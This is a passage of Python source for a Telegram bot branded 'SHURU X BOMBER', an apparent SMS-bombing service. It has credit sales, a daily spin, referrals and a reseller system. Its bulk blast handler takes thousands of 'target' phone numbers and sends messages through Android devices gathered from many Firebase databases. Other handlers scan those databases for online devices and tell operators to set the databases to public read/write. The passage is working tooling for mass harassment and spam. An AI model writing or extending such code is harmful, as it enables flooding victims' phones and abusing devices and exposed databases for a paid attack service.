    ref_credits = d.get("settings", {}).get("ref_credits", 3)

    me = await cq.bot.get_me()
    await cq.message.edit_text(
        f"{em(EMOJI_STAR, '👥')} <b>Referral Program</b>\n\n"
        f"Apna referral code share karein aur har successful referral pe <b>{ref_credits}</b> credits paayein!\n\n"
        f"{em(EMOJI_GIFT, '🎁')} Your Code: <code>{code}</code>\n\n"
        f"{em(EMOJI_GEAR, '🔗')} Share Link:\n"
        f"https://t.me/{me.username}?start={code}",
        reply_markup=kb([(f"{sc('back')}", "user:home")]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "user:stats")
async def user_stats(cq: CallbackQuery, state: FSMContext):
    await cq.answer()
    d = load()
    uid = cq.from_user.id
    udata = d["users"].get(str(uid), {})
    stats = d.get("stats", {})

    await cq.message.edit_text(
        f"{em(EMOJI_STAR, '📊')} <b>Your Stats</b>\n\n"
        f"{em(EMOJI_MONEY, '💰')} Credits: <b>{udata.get('credits', 0)}</b>\n"
        f"{em(EMOJI_CHECK, '📤')} SMS Sent: <b>{udata.get('uses', 0)}</b>\n"
        f"{em(EMOJI_GEAR, '📅')} Joined: <b>{fmt_time(udata.get('joined_at', 0))}</b>\n\n"
        f"{em(EMOJI_STAR, '📈')} Bot Total Sent: <b>{stats.get('total_sent', 0)}</b>",
        reply_markup=kb([(f"{sc('back')}", "user:home")]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "user:sms_history")
async def user_sms_history(cq: CallbackQuery, state: FSMContext):
    await cq.answer()
    d = load()
    uid = cq.from_user.id
    history = d.get("sms_history", {}).get(str(uid), [])[-10:]

    if not history:
        text = f"{em(EMOJI_GEAR, '📜')} <b>Your SMS History</b>\n\n<i>Abhi tak koi SMS send nahi kiya.</i>"
    else:
        lines = [f"{em(EMOJI_GEAR, '📜')} <b>Your SMS History</b> (Last 10)\n"]
        for i, entry in enumerate(reversed(history), 1):
            ts = fmt_time(entry.get("timestamp", 0))
            num = entry.get("number", "Unknown")
            msg_preview = entry.get("message", "")[:30]
            status = entry.get("status", "unknown")
            status_icon = em(EMOJI_CHECK, "✅") if status == "sent" else em(EMOJI_CROSS, "🛑") if status == "stopped" else em(EMOJI_WARNING, "⏳")
            lines.append(f"{i}. [{ts}] {status_icon} <code>{mask_number(num)}</code> — {msg_preview}...")
        text = "\n".join(lines)

    await cq.message.edit_text(text, reply_markup=kb([(f"{sc('back')}", "user:home")]), parse_mode="HTML")

# =====================================================
# 💫 DAILY SPIN SYSTEM
# =====================================================
SPIN_MAX_CREDITS = 700
SPIN_COOLDOWN_HOURS = 24

def get_spin_data(uid: int, d: dict) -> dict:
    return d.get("users", {}).get(str(uid), {}).get("spin", {})

def can_spin(uid: int, d: dict) -> tuple[bool, int]:
    """Returns (can_spin, seconds_remaining)"""
    spin = get_spin_data(uid, d)
    last = spin.get("last_spin", 0)
    cooldown = SPIN_COOLDOWN_HOURS * 3600
    now = int(time.time())
    remaining = max(0, (last + cooldown) - now)
    return remaining == 0, remaining

def do_spin(uid: int, d: dict) -> int:
    """Execute spin, return credits won (1 to SPIN_MAX_CREDITS)."""
    # Weighted: smaller prizes more common
    prize = random.choices(
        population=[
            random.randint(1, 50),
            random.randint(50, 150),
            random.randint(150, 300),
            random.randint(300, 500),
            random.randint(500, 700),
        ],
        weights=[40, 30, 15, 10, 5],
        k=1
    )[0]
    prize = min(prize, SPIN_MAX_CREDITS)
    now = int(time.time())
    uid_key = str(uid)
    d.setdefault("users", {}).setdefault(uid_key, {})
    d["users"][uid_key].setdefault("spin", {})["last_spin"] = now
    add_credits(uid, prize, d)
    save(d)
    return prize

SPIN_EMOJIS = ["🎰", "🎲", "🎡", "🎪", "💫", "⭐", "🌟", "💥", "🔥", "💎"]
SPIN_SLOTS = ["🍒", "🍋", "🍊", "🍇", "⭐", "💎", "🔥", "7️⃣", "🎯", "💰"]

def spin_slot_display() -> str:
    return f"[ {random.choice(SPIN_SLOTS)} | {random.choice(SPIN_SLOTS)} | {random.choice(SPIN_SLOTS)} ]"

@R.callback_query(F.data == "user:spin")
async def user_spin_cb(cq: CallbackQuery):
    d = load()
    uid = cq.from_user.id
    ok, remaining = can_spin(uid, d)
    if not ok:
        hrs = remaining // 3600
        mins = (remaining % 3600) // 60
        await cq.answer(f"⏳ Next spin in {hrs}h {mins}m!", show_alert=True)
        return
    prize = do_spin(uid, d)
    bal = get_user_credits(uid, load())
    slot = spin_slot_display()
    emoji = random.choice(SPIN_EMOJIS)
    await cq.message.edit_text(
        f"<b>💫 𝐒𝐇𝐔𝐑𝐔 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑 — DAILY SPIN</b>\n"
        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n\n"
        f"{emoji} <b>Spinning...</b> {emoji}\n\n"
        f"<code>{slot}</code>\n\n"
        f"🎉 <b>Congratulations!</b>\n"
        f"💰 <b>You Won: +{prize} Credits!</b>\n"
        f"💳 <b>New Balance: {bal} CR</b>\n\n"
        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"<i>⏳ Next spin available in 24 hours</i>",
        reply_markup=kb([
            ("🏠 Home", "user:home"),
            ("💳 Buy Credits", "user:pricing")
        ]),
        parse_mode="HTML"
    )
    await cq.answer(f"🎉 You won {prize} credits!", show_alert=False)

@R.callback_query(F.data == "user:spin_check")
async def user_spin_check_cb(cq: CallbackQuery):
    d = load()
    uid = cq.from_user.id
    ok, remaining = can_spin(uid, d)
    if ok:
        await cq.message.edit_text(
            f"<b>💫 𝐒𝐇𝐔𝐑𝐔 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑 — DAILY SPIN</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n\n"
            f"🎰 <b>Your Daily Spin is READY!</b>\n\n"
            f"<i>Spin to win up to <b>{SPIN_MAX_CREDITS} Credits</b> FREE!</i>\n"
            f"<i>Every spin gives random credits — max 700 CR per spin!</i>",
            reply_markup=kb([
                ("🎰 SPIN NOW!", "user:spin"),
                ("🏠 Home", "user:home")
            ]),
            parse_mode="HTML"
        )
    else:
        hrs = remaining // 3600
        mins = (remaining % 3600) // 60
        bal = get_user_credits(uid, d)
        await cq.message.edit_text(
            f"<b>💫 𝐒𝐇𝐔𝐑𝐔 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑 — DAILY SPIN</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n\n"
            f"⏳ <b>Already spun today!</b>\n\n"
            f"🕐 <b>Next spin in: {hrs}h {mins}m</b>\n"
            f"💳 <b>Current Balance: {bal} CR</b>",
            reply_markup=kb([
                ("🏠 Home", "user:home"),
                ("💳 Buy Credits", "user:pricing")
            ]),
            parse_mode="HTML"
        )
    await cq.answer()

@R.callback_query(F.data == "user:pricing")
async def user_pricing(cq: CallbackQuery, state: FSMContext):
    await cq.answer()
    d = load()
    plans = d.get("pricing", {}).get("plans", [])

    if not plans:
        await cq.answer("❌ Abhi koi plan available nahi!", show_alert=True)
        return

    text = f"{em(EMOJI_MONEY, '💰')} <b>Buy Credits</b>\n\n"
    for plan in plans:
        text += f"{em(EMOJI_STAR, '📋')} <b>{plan['name']}</b>\n"
        text += f"   {em(EMOJI_MONEY, '💰')} Price: <b>{plan['price']} {plan.get('currency', 'INR')}</b>\n"
        text += f"   {em(EMOJI_GIFT, '🎁')} Credits: <b>{plan['credits']}</b>\n\n"

    rows = []
    for plan in plans:
        rows.append([btn_url(f"Buy {sc(plan['name'][:20])}", plan['payment_link'], EMOJI_MONEY, "💳")])
    rows.append([btn("ʙᴀᴄᴋ", "user:home", EMOJI_GEAR, "🔙")])

    await cq.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=rows), parse_mode="HTML")

@R.callback_query(F.data == "user:info")
async def user_info(cq: CallbackQuery, state: FSMContext):
    await cq.answer()
    await cq.message.edit_text(
        f"{em(EMOJI_GEAR, 'ℹ️')} <b>SMS Blast Bot {_VERSION}</b>\n\n"
        f"{em(EMOJI_GEAR, '🤖')} Bot for sending bulk SMS via Firebase-connected Android devices.\n\n"
        f"{em(EMOJI_CROWN, '👤')} Developer: <a href='{SUPER_ADMIN_LINK}'>{SUPER_ADMIN_NAME}</a>\n"
        f"{em(EMOJI_BELL, '💬')} Support: Contact owner ({SUPER_ADMIN_NAME}) for any issues.\n\n"
        f"<i>Bot use karne ke liye credits chahiye. Referral se free credits paayein!</i>",
        reply_markup=kb([(f"{sc('back')}", "user:home")]),
        parse_mode="HTML",
        disable_web_page_preview=True
    )


@R.callback_query(F.data.in_({"owner:home", "owner:refresh"}))
async def owner_home(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    d = load()
    uid = cq.from_user.id
    if not is_owner(uid, d):
        await cq.answer("🚫 Owner only!", show_alert=True)
        return
    await cq.answer()
    try:
        await cq.message.edit_text(owner_panel_text(d), reply_markup=owner_kb(d), parse_mode="HTML")
    except TelegramBadRequest:
        pass

@R.callback_query(F.data.in_({"admin:home", "admin:refresh"}))
async def admin_home(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    d = load()
    uid = cq.from_user.id
    if not is_admin(uid, d):
        await cq.answer("🚫 Admin only!", show_alert=True)
        return
    await cq.answer()
    try:
        await cq.message.edit_text(admin_panel_text(d), reply_markup=admin_kb(d), parse_mode="HTML")
    except TelegramBadRequest:
        pass

@R.callback_query(F.data == "noop")
async def noop(cq: CallbackQuery):
    await cq.answer()


@R.message(Command("scan", "rescan", "devices"))
async def cmd_manual_scan(msg: Message):
    d = load()
    uid = msg.from_user.id
    if not is_admin(uid, d):
        await msg.answer(f"{em(EMOJI_CROSS, '⛔')} Only Admins/Owners!", parse_mode="HTML")
        return
    scan_msg = await msg.answer(
        f"⚡ <b>ULTRA Scan Starting...</b>\n"
        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"🔥 Firebase DBs: <b>{len(d.get('firebases', []))}</b>\n"
        f"<i>Scanning all devices in parallel...</i>",
        parse_mode="HTML"
    )
    start = time.time()
    devices = await get_all_online_devices(d)
    duration = time.time() - start
    global CACHED_DEVICES, LAST_SCAN_TIME
    CACHED_DEVICES = devices
    LAST_SCAN_TIME = time.time()

    # Count per firebase
    fbs = d.get("firebases", [])
    fb_lines = []
    for fb in fbs[:10]:
        cnt = sum(1 for dv in devices if dv["fb_id"] == fb["id"])
        fb_lines.append(f"  {'🟢' if cnt>0 else '🔴'} {fb.get('label','?')[:20]}: <b>{cnt}</b> devices")
    fb_summary = "\n".join(fb_lines) if fb_lines else "  No Firebase DBs"

    try:
        await scan_msg.edit_text(
            f"⚡ <b>ULTRA Scan Complete!</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            f"📡 <b>Total Devices:</b> <b>{len(devices)}</b>\n"
            f"🔥 <b>Firebase DBs:</b> <b>{len(fbs)}</b>\n"
            f"⏱ <b>Scan Time:</b> <b>{duration:.2f}s</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            f"{fb_summary}",
            parse_mode="HTML"
        )
    except Exception:
        pass


@R.message(Command("testfb", "fbtest"))
async def cmd_test_firebase(msg: Message):
    """Test Firebase write to first 3 DBs — owner/admin only."""
    d = load()
    uid = msg.from_user.id
    if not (is_owner(uid, d) or is_admin(uid, d)):
        await msg.answer("⛔ Only Owner/Admin!", parse_mode="HTML")
        return
    fbs = d.get("firebases", [])
    if not fbs:
        await msg.answer("❌ <b>Koi Firebase URL nahi hai!</b>\nPehle /addfb se add karo.", parse_mode="HTML")
        return
    wait_msg = await msg.answer(
        f"🔬 <b>Firebase Write Test</b>\n"
        f"<code>━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"🔧 Testing first {min(3, len(fbs))} Firebase DBs...\n"
        f"<i>Please wait...</i>",
        parse_mode="HTML"
    )
    lines = []
    for fb in fbs[:3]:
        ok, status, body = await test_firebase_write(fb["url"])
        icon = "✅" if ok else "❌"
        label = fb.get("label", fb["url"][:30])
        lines.append(
            f"{icon} <b>{label[:25]}</b>\n"
            f"   HTTP <code>{status}</code> | <code>{body[:60]}</code>"
        )
    result_text = "\n\n".join(lines)
    summary = "🟢 <b>Firebase writes working!</b>" if all(
        "✅" in l for l in lines
    ) else "🔴 <b>Firebase writes BLOCKED!</b>\nFix database rules — set read/write to <code>true</code>"
    try:
        await wait_msg.edit_text(
            f"🔬 <b>Firebase Write Test Results</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n\n"
            f"{result_text}\n\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            f"{summary}\n\n"
            f"💡 <i>Agar ❌ aa raha hai to Firebase Console → Rules → Change to:</i>\n"
            f'<code>{{"rules":{{".read":true,".write":true}}}}</code>',
            parse_mode="HTML"
        )
    except Exception as e:
        await msg.answer(f"Test done: {lines}", parse_mode="HTML")


# ===========================================================================
# 🧹 CLEAN DEAD FIREBASE HANDLER
# ===========================================================================
@R.callback_query(F.data == "owner:fb:clean_dead")
async def owner_fb_clean_dead_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    fbs = d.get("firebases", [])
    if not fbs:
        await cq.answer("❌ Koi Firebase nahi hai!", show_alert=True)
        return
    await cq.answer("🔍 Testing Firebase DBs...")
    test_msg = await cq.message.edit_text(
        f"🧹 <b>Dead Firebase Cleaner</b>\n"
        f"<code>{'━'*28}</code>\n"
        f"🔍 Testing <b>{len(fbs)}</b> Firebase DBs...\n"
        f"<i>⏳ Please wait, checking each DB...</i>",
        parse_mode="HTML"
    )

    dead_ids = []
    alive_count = 0
    connector = aiohttp.TCPConnector(limit=200, ssl=_SSL_CTX, ttl_dns_cache=300)
    timeout = aiohttp.ClientTimeout(total=4)

    async with aiohttp.ClientSession(connector=connector, timeout=timeout) as sess:
        async def _test_fb(fb):
            url = fb["url"].rstrip("/") + "/clients.json?shallow=true"
            try:
                async with sess.get(url, ssl=_SSL_CTX) as r:
                    if r.status == 200:
                        txt = (await r.text()).strip()
                        if txt and txt != "null":
                            return fb["id"], True
            except Exception:
                pass
            return fb["id"], False

        results = await asyncio.gather(*[_test_fb(fb) for fb in fbs], return_exceptions=True)

    for res in results:
        if isinstance(res, tuple):
            fb_id, alive = res
            if alive:
                alive_count += 1
            else:
                dead_ids.append(fb_id)

    if not dead_ids:
        await cq.message.edit_text(
            f"✅ <b>Sab Firebase DBs Alive Hain!</b>\n"
            f"<code>{'━'*28}</code>\n"
            f"🟢 <b>Total Alive:</b> <b>{alive_count}</b>\n"
            f"🔴 <b>Dead:</b> <b>0</b>\n\n"
            f"<i>Koi removal needed nahi!</i>",
            reply_markup=kb([("🔙 Back", "owner:fb:menu")]),
            parse_mode="HTML"
        )
        return

    # Store dead IDs in state for confirmation
    await state.update_data(dead_fb_ids=dead_ids)
    await cq.message.edit_text(
        f"🧹 <b>Dead Firebase Cleaner</b>\n"
        f"<code>{'━'*28}</code>\n"
        f"🟢 <b>Alive DBs:</b> <b>{alive_count}</b>\n"
        f"🔴 <b>Dead DBs:</b> <b>{len(dead_ids)}</b>\n\n"
        f"⚠️ <b>Confirm: {len(dead_ids)} dead DBs remove karne hain?</b>\n"
        f"<i>Only 100% dead DBs will be removed (no response/error).</i>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text=f"✅ Haan, {len(dead_ids)} Remove Karo", callback_data="owner:fb:clean_confirm")],
            [InlineKeyboardButton(text="❌ Cancel", callback_data="owner:fb:menu")]
        ]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:fb:clean_confirm")
async def owner_fb_clean_confirm(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    fsmd = await state.get_data()
    dead_ids = set(fsmd.get("dead_fb_ids", []))
    await state.clear()
    if not dead_ids:
        await cq.answer("❌ Nothing to remove!", show_alert=True)
        return
    before = len(d.get("firebases", []))
    d["firebases"] = [fb for fb in d.get("firebases", []) if fb["id"] not in dead_ids]
    after = len(d["firebases"])
    removed = before - after
    # Clean from cache too
    global CACHED_DEVICES, FB_DEVICE_COUNTS
    CACHED_DEVICES = [dev for dev in CACHED_DEVICES if dev.get("fb_id") not in dead_ids]
    for did in dead_ids:
        FB_DEVICE_COUNTS.pop(did, None)
        DEAD_FB_CACHE.pop(did, None)
    save(d)
    await cq.message.edit_text(
        f"✅ <b>Dead Firebase Cleanup Complete!</b>\n"
        f"<code>{'━'*28}</code>\n"
        f"🗑 <b>Removed:</b> <b>{removed}</b> dead DBs\n"
        f"🟢 <b>Remaining:</b> <b>{after}</b> alive DBs\n\n"
        f"<i>🚀 Scanner will be faster now!</i>",
        reply_markup=kb([("🔙 Back to Firebase", "owner:fb:menu")]),
        parse_mode="HTML"
    )

# ===========================================================================
# 🔬 SMS DEBUG HANDLER
# ===========================================================================
@R.callback_query(F.data == "owner:sms_debug")
async def owner_sms_debug(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    fbs = d.get("firebases", [])
    if not fbs:
        await cq.answer("❌ Koi Firebase nahi!", show_alert=True)
        return
    await cq.answer("🔬 Running debug...")
    msg = await cq.message.edit_text(
        "🔬 <b>SMS Debug Test Running...</b>\n<i>Testing Firebase writes...</i>",
        parse_mode="HTML"
    )
    lines = []
    for fb in fbs[:5]:
        ok, status, body = await test_firebase_write(fb["url"])
        icon = "✅" if ok else "❌"
        label = fb.get("label", fb["url"][:25])
        lines.append(f"{icon} <b>{label[:22]}</b> → HTTP <code>{status}</code>")
    all_ok = all("✅" in l for l in lines)
    summary = "🟢 <b>Firebase writes OK! SMS delivery should work.</b>" if all_ok else "🔴 <b>Firebase writes BLOCKED!</b>\\nFix: Firebase Console → Rules → <code>{\".read\":true,\".write\":true}</code>"
    devices = get_cached_devices()
    await msg.edit_text(
        f"🔬 <b>SMS Delivery Debug Report</b>\n"
        f"<code>{'━'*28}</code>\n"
        f"📱 <b>Online Devices:</b> <b>{len(devices)}</b>\n"
        f"🔥 <b>Firebase DBs:</b> <b>{len(fbs)}</b>\n"
        f"<code>{'━'*28}</code>\n"
        f"<b>Write Test Results (First 5):</b>\n"
        + "\n".join(lines) +
        f"\n<code>{'━'*28}</code>\n{summary}\n\n"
        f"💡 <i>Agar sab ✅ aur bhi SMS nahi aa raha → Android SMS app check karo (SmsGateway/SMSBomber app)</i>",
        reply_markup=kb([("🔙 Back", "owner:home")]),
        parse_mode="HTML"
    )

# ===========================================================================
# 💣 BULK SMS BLAST — Send to 1,500–3,000 numbers simultaneously
# ===========================================================================
@R.callback_query(F.data.in_({"user:bulk_blast", "owner:bulk_blast"}))
async def bulk_blast_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    is_own = is_owner(uid, d)
    is_adm = is_admin(uid, d)
    if not is_own and not is_adm and not can_use(uid, d):
        await cq.answer("🚫 Access nahi hai!", show_alert=True)
        return
    await state.update_data(bulk_numbers=[])
    await state.set_state(S.send_numbers_bulk)
    await cq.message.edit_text(
        f"💣 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝐌𝗕𝗘𝗥</b> — 🎯 HYPER BULK BLAST\n"
        f"<code>{'━'*28}</code>\n\n"
        f"<b>📋 STEP 1 — TARGET NUMBERS (UP TO {MAX_BULK_NUMBERS:,})</b>\n\n"
        f"• <b>Text paste:</b> comma / newline / space separated\n"
        f"<code>+919876543210, +918765432109</code>\n\n"
        f"• <b>File upload (Recommended for 1500–3000):</b>\n"
        f"Apni <code>.txt</code> ya <code>.csv</code> file direct bhejo!\n\n"
        f"<i>⚡ Capacity: {MAX_BULK_NUMBERS:,} numbers | 500+ numbers in 10–20 sec!</i>",
        reply_markup=kb([("❌ Cancel", "user:home" if not is_own else "owner:home")]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "bulk:add_more")
async def bulk_add_more_numbers(cq: CallbackQuery, state: FSMContext):
    await cq.answer()
    fsmd = await state.get_data()
    cur_count = len(fsmd.get("bulk_numbers", []))
    await state.set_state(S.send_numbers_bulk)
    await cq.message.edit_text(
        f"➕ <b>Add More Numbers</b> (Currently: <b>{cur_count:,}</b> / <b>{MAX_BULK_NUMBERS:,}</b>)\n\n"
        f"Agla batch paste karo ya <code>.txt/.csv</code> file bhejo:",
        reply_markup=kb([("❌ Cancel", "user:home")]),
        parse_mode="HTML"
    )

@R.message(S.send_numbers_bulk)
async def bulk_got_numbers(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    is_own = is_owner(uid, d)
    new_nums, total_found = await extract_numbers_from_message(
        msg,
        protected_nums=PROTECTED_NUMBERS,
        allow_protected=is_own,
        limit=MAX_BULK_NUMBERS,
    )
    if total_found == -1:
        await msg.answer("❌ Sirf <code>.txt</code> ya <code>.csv</code> file bhejo ya numbers paste karo!", parse_mode="HTML")
        return
    if not new_nums:
        await msg.answer(
            f"❌ <b>Valid numbers nahi mile!</b>\n"
            f"Format: <code>+919876543210</code>, comma/newline separated, ya <code>.txt</code> file bhejo.",
            parse_mode="HTML"
        )
        return

    fsmd = await state.get_data()
    existing = fsmd.get("bulk_numbers", [])
    seen = set(existing)
    merged = list(existing)
    for n in new_nums:
        if n not in seen:
            seen.add(n)
            merged.append(n)
            if len(merged) >= MAX_BULK_NUMBERS:
                break

    if total_found > MAX_BULK_NUMBERS or len(existing) + len(new_nums) > MAX_BULK_NUMBERS:
        await msg.answer(
            f"⚠️ Max <b>{MAX_BULK_NUMBERS:,}</b> numbers allowed! First <b>{len(merged):,}</b> unique numbers locked.",
            parse_mode="HTML"
        )

    await state.update_data(bulk_numbers=merged)
    await state.set_state(S.send_message)
    kb_rows = []
    if len(merged) < MAX_BULK_NUMBERS:
        kb_rows.append([InlineKeyboardButton(text=f"➕ Add More Numbers ({len(merged):,}/{MAX_BULK_NUMBERS:,})", callback_data="bulk:add_more")])
    kb_rows.append([InlineKeyboardButton(text="❌ Cancel", callback_data="owner:home" if is_own else "user:home")])
    await msg.answer(
        f"✅ <b>{len(merged):,} unique number(s) locked!</b>\n"
        f"<code>{'━'*28}</code>\n"
        + "\n".join([f"🎯 <code>{mask_number(n)}</code>" for n in merged[:5]])
        + (f"\n<i>...and {len(merged)-5:,} more targets</i>" if len(merged) > 5 else "")
        + f"\n<code>{'━'*28}</code>\n\n"
        f"<b>📝 STEP 2 — MESSAGE</b>\n\n"
        f"Jo message bhejni hai type karo (ya aur numbers add karne ke liye neeche button dabao):",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=kb_rows),
        parse_mode="HTML"
    )

# ===========================================================================
# 🤝 RESELL SYSTEM — OWNER ONLY
# ===========================================================================
@R.callback_query(F.data == "owner:resell:menu")
async def owner_resell_menu(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    if not is_owner(uid, d):
        await cq.answer("🚫 Main Owner Only!", show_alert=True)
        return
    resellers = d.get("resellers", {})
    text = (
        f"🤝 <b>Resell System</b>\n"
        f"<code>{'━'*28}</code>\n"
        f"👥 <b>Active Resellers:</b> <b>{len(resellers)}</b>\n\n"
    )
    if resellers:
        for uid_str, rdata in list(resellers.items())[:10]:
            status = "🟢 Running" if rdata.get("started") else "🔴 Stopped"
            exp_at = rdata.get("expires_at", 0)
            import datetime as _dt3, time as _time3
            if exp_at > 0:
                remaining = max(0, int((exp_at - _time3.time()) / 86400))
                if _time3.time() > exp_at:
                    exp_badge = " ⛔ <b>EXPIRED</b>"
                else:
                    exp_badge = f" ⏳ {remaining}d left"
            else:
                exp_badge = " ♾ Lifetime"
            r_u_cnt = len(rdata.get("users", {}))
            text += f"• <code>{uid_str}</code> — <b>{rdata.get('brand_name','?')}</b> ({r_u_cnt}u) — {status}{exp_badge}\n"
        if len(resellers) > 10:
            text += f"<i>...and {len(resellers)-10} more resellers</i>\n"
    else:
        text += "<i>Abhi koi reseller nahi hai.</i>\n"
    text += f"\n<code>{'━'*28}</code>\n<i>Select option below 👇</i>"

    rows = [
        [InlineKeyboardButton(text="➕ Naya Reseller Add", callback_data="owner:resell:add")],
        [InlineKeyboardButton(text="⏳ Expiry Extend Karo", callback_data="owner:resell:extend_menu")],
        [InlineKeyboardButton(text="🗑 Reseller Remove", callback_data="owner:resell:remove")],
        [InlineKeyboardButton(text="🔙 Back", callback_data="owner:home")]
    ]
    await cq.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=rows), parse_mode="HTML")

@R.callback_query(F.data == "owner:resell:add")
async def owner_resell_add_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.resell_brand)
    await cq.message.edit_text(
        f"🤝 <b>Add Reseller</b>\n"
        f"<code>{'━'*28}</code>\n\n"
        f"<b>Step 1/4 — Bot Ka Brand Naam</b>\n\n"
        f"Reseller ke bot ka naam kya rakhna hai?\n"
        f"<i>Example: XYZ Bomber, ABC SMS Blast</i>",
        reply_markup=kb([("❌ Cancel", "owner:resell:menu")]),
        parse_mode="HTML"
    )

@R.message(S.resell_brand)
async def resell_got_brand(msg: Message, state: FSMContext):
    if not is_owner(msg.from_user.id, load()):
        await state.clear()
        return
    await state.update_data(resell_brand=msg.text.strip())
    await state.set_state(S.resell_owner_chat_id)
    await msg.answer(
        f"✅ <b>Brand: {msg.text.strip()}</b>\n\n"
        f"<b>Step 2/4 — Reseller Ka Chat ID</b>\n\n"
        f"Jisko reseller banana hai uska <b>Telegram Chat ID</b> bhejo:\n"
        f"<i>(Use /myid command to get ID)</i>",
        reply_markup=kb([("❌ Cancel", "owner:resell:menu")]),
        parse_mode="HTML"
    )

@R.message(S.resell_owner_chat_id)
async def resell_got_chat_id(msg: Message, state: FSMContext):
    if not is_owner(msg.from_user.id, load()):
        await state.clear()
        return
    try:
        chat_id = int(msg.text.strip())
    except:
        await msg.answer("❌ Valid numeric Chat ID bhejo!", parse_mode="HTML")
        return
    await state.update_data(resell_chat_id=chat_id)
    await state.set_state(S.resell_owner_username)
    await msg.answer(
        f"✅ <b>Chat ID: <code>{chat_id}</code></b>\n\n"
        f"<b>Step 3/4 — Reseller Ka Username</b>\n\n"
        f"Reseller ka Telegram @username bhejo:\n"
        f"<i>Example: @john_doe</i>",
        reply_markup=kb([("❌ Cancel", "owner:resell:menu")]),
        parse_mode="HTML"
    )

@R.message(S.resell_owner_username)
async def resell_got_username(msg: Message, state: FSMContext):
    if not is_owner(msg.from_user.id, load()):
        await state.clear()
        return
    uname = msg.text.strip().lstrip("@")
    await state.update_data(resell_username=uname)
    await state.set_state(S.resell_expiry)
    await msg.answer(
        f"✅ <b>Username: @{uname}</b>\n\n"
        f"<b>Step 4/5 — Reseller Expiry</b>\n\n"
        f"Reseller ka <b>plan kitne din ka</b> hoga?\n"
        f"<i>Number of days likhein, <code>0</code> = Lifetime (no expiry)</i>\n\n"
        f"⏳ Examples: <code>7</code> (1 week) · <code>30</code> (1 month) · <code>365</code> (1 year) · <code>0</code> (Lifetime)",
        reply_markup=kb([("❌ Cancel", "owner:resell:menu")]),
        parse_mode="HTML"
    )

@R.message(S.resell_bot_token)

async def resell_got_token(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    if not is_owner(uid, d):
        await state.clear()
        return
    token = msg.text.strip()
    # Validate token format
    if ":" not in token or len(token) < 20:
        await msg.answer("❌ Invalid token format! @BotFather se sahi token lo.", parse_mode="HTML")
        return
    # Test token
    wait = await msg.answer("🔄 <b>Token validate kar raha hoon...</b>", parse_mode="HTML")
    try:
        test_bot = Bot(token=token)
        me = await test_bot.get_me()
        await test_bot.session.close()
        bot_username = me.username
        bot_name = me.full_name
    except Exception as e:
        await wait.edit_text(f"❌ <b>Token Invalid!</b>\n<code>{str(e)[:100]}</code>", parse_mode="HTML")
        await state.clear()
        return

    fsmd = await state.get_data()
    brand = fsmd.get("resell_brand", "Reseller Bot")
    resell_chat_id = fsmd.get("resell_chat_id")
    resell_username = fsmd.get("resell_username", "")
    await state.clear()

    # Save reseller data
    reseller_uid_str = str(resell_chat_id)
    resell_days = fsmd.get("resell_days", 0)
    resell_expires_at = fsmd.get("resell_expires_at", 0)
    d.setdefault("resellers", {})[reseller_uid_str] = {
        "token": token,
        "brand_name": brand,
        "bot_username": bot_username,
        "bot_name": bot_name,
        "owner_chat_id": resell_chat_id,
        "owner_username": resell_username,
        "created_by": uid,
        "created_at": int(time.time()),
        "expires_at": resell_expires_at,
        "plan_days": resell_days,
        "started": False,
        "users": {},
        "redeem_codes": {}
    }
    # Register reseller as user if not already
    reg_user(resell_chat_id, resell_username, d, username=f"@{resell_username}")
    save(d)

    # Launch child bot
    asyncio.create_task(start_reseller_bot(token, brand, resell_chat_id, resell_username, reseller_uid_str))

    import datetime as _dt2
    if resell_expires_at > 0:
        exp_disp = _dt2.datetime.fromtimestamp(resell_expires_at).strftime("%d %b %Y")
        expiry_line = f"⏳ <b>Expires:</b> <code>{exp_disp}</code> ({resell_days} days)\n"
    else:
        expiry_line = "♾ <b>Plan:</b> <b>Lifetime</b>\n"
    await wait.edit_text(
        f"✅ <b>Reseller Bot Created!</b>\n"
        f"<code>{'━'*28}</code>\n"
        f"🤖 <b>Bot:</b> @{bot_username} ({bot_name})\n"
        f"🏷 <b>Brand:</b> {brand}\n"
